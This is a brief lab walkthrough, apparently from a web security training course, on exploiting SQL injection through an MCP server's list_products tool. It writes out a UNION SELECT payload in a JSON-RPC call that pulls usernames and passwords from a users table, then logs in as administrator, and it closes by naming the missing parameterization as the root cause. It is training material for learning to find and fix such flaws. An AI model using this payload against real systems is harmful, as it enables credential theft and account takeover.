\# MCP SQL Injection



\### Lab: Retrieve administrator credentials using UNION-based SQL injection.



1\. \*\*Open the lab:\*\* Visit the website using Burp Browser. Notice category filtering is unavailable.



2\. \*\*Initialize MCP:\*\* Send `POST /mcp` with the initialization JSON body.



3\. \*\*List tools:\*\* Send:

&#x20;  ```json

&#x20;  {"jsonrpc":"2.0","id":2,"method":"tools/list"}

&#x20;  ```

&#x20;  Notice `list\_products` accepts an optional `category` argument.



4\. \*\*Test SQL injection:\*\* Send a single quote (`'`) as the category. The error suggests SQL injection.



5\. \*\*Exploit UNION:\*\* Retrieve usernames and passwords from the `users` table using:

&#x20;  ```json

&#x20;  {"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"list\_products","arguments":{"category":"' UNION SELECT username, password FROM users--"}}}

&#x20;  ```



6\. \*\*Find credentials:\*\* Locate the `administrator` entry in the response. Its description contains the password.



7\. \*\*Solve the lab:\*\* Open My account and log in as `administrator`.



\*\*Vulnerability:\*\* SQL Injection (UNION-based).



\*\*Root cause:\*\* User-controlled input is directly inserted into an SQL query without proper parameterization.

